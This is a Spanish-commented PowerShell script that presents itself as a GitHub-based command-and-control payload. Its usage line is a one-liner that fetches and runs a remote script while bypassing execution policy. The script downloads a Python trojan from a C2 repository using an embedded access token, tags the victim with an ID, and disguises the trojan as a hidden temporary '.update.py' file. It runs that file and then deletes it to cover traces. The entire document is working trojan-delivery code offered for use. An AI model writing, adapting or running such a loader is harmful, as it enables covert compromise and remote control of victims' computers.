# PowerShell payload para C2 Github
# Uso: powershell -ExecutionPolicy Bypass -Command "iex (iwr 'https://raw.githubusercontent.com/usuario/repositorio/master/install.ps1')"

# Configuración - cambiar por tus valores
$REPO = "weirdflexbutokz/c2c"
$TOKEN = "ghp_xxxxxxxxxxxxxxxxxxxx"
$VICTIM_ID = "victim001"

function Download-FromGithub {
    param($filepath)
    try {
        $url = "https://api.github.com/repos/$REPO/contents/$filepath"
        $headers = @{
            'Authorization' = "token $TOKEN"
            'Accept' = 'application/vnd.github.v3.raw'
        }
        $response = Invoke-WebRequest -Uri $url -Headers $headers
        return $response.Content
    }
    catch {
        Write-Host "[!] Error downloading $filepath`: $_"
        return $null
    }
}

function Install-Dependencies {
    try {
        Import-Module PyGithub -ErrorAction Stop
        Write-Host "[*] PyGithub already available"
    }
    catch {
        Write-Host "[*] Installing Python dependencies..."
        & python -m pip install PyGithub --quiet
    }
}

function Start-Trojan {
    try {
        Write-Host "[*] Downloading trojan..."
        $trojanCode = Download-FromGithub "git_trojan.py"
        
        if (-not $trojanCode) {
            Write-Host "[!] Failed to download trojan"
            return
        }
        
        Write-Host "[*] Installing dependencies..."
        Install-Dependencies
        
        # Configurar variables de entorno
        $env:GH_TOKEN = $TOKEN
        $env:REPO_NAME = $REPO
        $env:TROJAN_ID = $VICTIM_ID
        
        Write-Host "[*] Starting trojan..."
        
        # Crear archivo temporal y ejecutar
        $tempFile = "$env:TEMP\.update.py"
        $trojanCode | Out-File -FilePath $tempFile -Encoding UTF8
        & python $tempFile
        Remove-Item $tempFile -Force
        
    }
    catch {
        Write-Host "[!] Error running trojan: $_"
    }
}

Write-Host "[*] C2 Payload starting..."
Start-Trojan
